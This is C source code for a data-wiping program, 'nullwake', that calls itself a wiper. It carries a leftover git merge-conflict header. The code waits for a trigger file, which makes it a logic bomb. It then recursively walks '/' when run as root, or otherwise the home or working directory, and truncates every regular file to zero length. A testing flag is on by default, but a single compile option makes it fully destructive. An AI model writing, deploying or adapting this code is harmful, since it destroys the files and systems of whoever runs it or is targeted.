<<<<<<< HEAD
// name : nullwake.c
=======
// name : main.c
>>>>>>> dev
// date : 2026-12-01
// std  : C 23 standard

//---------------------------------- include header files -------------------------------
#define _DEFAULT_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

//--------------------------------- definitions and globals-----------------------------
#ifndef TESTING
#define TESTING true
#endif

#ifndef TRIGGER_RETRY_DURATION
#define TRIGGER_RETRY_DURATION 3
#endif

static const char *testdir = "../test";
static const size_t MAX_PATH_SIZE = 512;

// states of the target directory
typedef enum : int {
    TESTDIR,
    ROOT,
    HOME,
    CWD
} tdir_state;

//-------------------------------- function declarations --------------------------------
bool is_root(void);
bool logic(void);
int set_target_directory(char *target);
int walk_directory(DIR *dir);

//--------------------------------------- main program ----------------------------------
int main(void) {
    // target directory;
    char target[MAX_PATH_SIZE];
    tdir_state state = set_target_directory(target);
    switch (state) {
    case TESTDIR:
        puts("[info] : wiper is in testing mode...");
        break;
    case ROOT:
        puts("[info] : wiper is in root mode...");
        break;
    case HOME:
        puts("[info] : wiper is in home mode...");
        break;
    case CWD:
        puts("[info] : wiper is in cwd mode...");
        break;
    default:
        fprintf(stderr, "[error] : some error has occured...\n");
    }
    printf("[info] : target => %s\n", target);
    int fd = open(target, O_RDONLY | O_NOFOLLOW | O_CLOEXEC | O_DIRECTORY);
    if (fd == -1) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] => permission denied to open target directory\n");
            return EXIT_FAILURE;
        }
        perror("open failed");
        return EXIT_FAILURE;
    }
    DIR *dir_target = fdopendir(fd);
    walk_directory(dir_target);
    closedir(dir_target);
    return EXIT_SUCCESS;
}

//-------------------------------------- function definitons -----------------------------
// check by getting the effective user id of the caller
bool is_root(void) {
    int euid = 1000;
    // geteuid never fails
    euid = geteuid();
    if (euid == 0) {
        return true;
    }
    return false;
}

// set the target directory from which walking should start;
int set_target_directory(char *target) {
    if (TESTING) {
        strcpy(target, testdir);
        return TESTDIR;
    } else if (is_root()) {
        strcpy(target, "/");
        return ROOT;
    } else {
        const char *home = getenv("HOME");
        // if home not set
        if (!home) {
            if (!getcwd(target, MAX_PATH_SIZE)) {
                perror("getcwd failed");
                // try using the cwd, and if it does not work, use relative cwd.
                strcpy(target, "./");
                return CWD;
            }
            return CWD;
        } else {
            strcpy(target, home);
            return HOME;
        }
    }
    // impossible to reach here;
    return HOME;
}

int walk_directory(DIR *dir) {
    if (!logic()) {
        fprintf(stderr, "[error] : trigger not yet activated...\n");
        return -1;
    }
    int count = 0;
    // walks the directory;
    if (!dir) {
        fprintf(stderr, "[error] : invalid directory pointer passed\n");
        return -1;
    }

    int dfd = dirfd(dir);
    if (dfd == -1) {
        perror("dirfd failed");
        return -1;
    }

    // create the dentry entry;
    struct dirent *entry = {0};
    while ((entry = readdir(dir)) != NULL) {

        // try checking the permission (if fstatat succeeds, nececessarily, openat should succeed)
        // fstatat for distinguishing between a directory / non-directory
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }
        struct stat st = {0};
        if (fstatat(dfd, entry->d_name, &st, AT_SYMLINK_NOFOLLOW) == -1) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : permission denied for entry => %s\n", entry->d_name);
                continue;
            }
            perror("fstatat failed");
            continue;
        }
        if (S_ISDIR(st.st_mode)) {
            int sfd = openat(dfd, entry->d_name, O_RDONLY | O_NOFOLLOW | O_CLOEXEC | O_DIRECTORY);
            if (sfd == -1) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to open directory => %s\n", entry->d_name);
                    continue;
                }
                perror("openat failed");
                continue;
            }

            // convert directory file descriptor to dir pointer using fdopendir
            DIR *subdir = fdopendir(sfd);
            if (!subdir) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to open directory => %s\n", entry->d_name);
                    close(sfd);
                    continue;
                }
                perror("openat failed");
                close(sfd);
                continue;
            }
            int subcount = walk_directory(subdir);
            if (subcount != -1) {
                count += subcount;
            }

            // closedir handles the closing of the file descriptor;
            closedir(subdir);
            // no need to call close(sfd);
        } else {
            // opens everything and anything that is not a directory;
            // does not follow the symlinks; (open in write mode)
            int fd = openat(dfd, entry->d_name, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_NONBLOCK);
            if (fd == -1) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to open file => %s\n", entry->d_name);
                    continue;
                }
                perror("openat failed");
                continue;
            }

            ssize_t nbytes = write(fd, NULL, 0);
            if (nbytes == -1) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to write file => %s\n", entry->d_name);
                    close(fd);
                    continue;
                }
                // close the file descriptor before continuing;
                perror("write failed");
                close(fd);
                continue;
            }
            // increment for successful writes;
            count++;
            close(fd);
        }
    }
    return count;
}

bool logic(void) {
    const char *triggerfile = "nullwake.activate";
    char triggerpath[MAX_PATH_SIZE];
    if (!TESTING) {
        if (is_root()) {
            snprintf(triggerpath, MAX_PATH_SIZE, "/%s", triggerfile);
        } else {
            char *home = getenv("HOME");
            if (!home) {
                snprintf(triggerpath, MAX_PATH_SIZE, "./%s", triggerfile);
            } else {
                snprintf(triggerpath, MAX_PATH_SIZE, "%s/%s", home, triggerfile);
            }
        }
    } else {
        snprintf(triggerpath, MAX_PATH_SIZE, "%s/%s", testdir, triggerfile);
    }

    struct stat st = {0};
    while (true) {
        sleep((unsigned int)TRIGGER_RETRY_DURATION);
        if (lstat(triggerpath, &st) == -1) {
            if (errno == EACCES) {
                return true;
            }
            if (errno == ENOENT) {
                fprintf(stderr, "[error] : logic not yet triggered\n");
                continue;
            }
            continue;
        }
        if (!S_ISREG(st.st_mode)) {
            fprintf(stderr, "[error] : few steps away\n");
            continue;
        }
        return true;
    }
    return true;
}
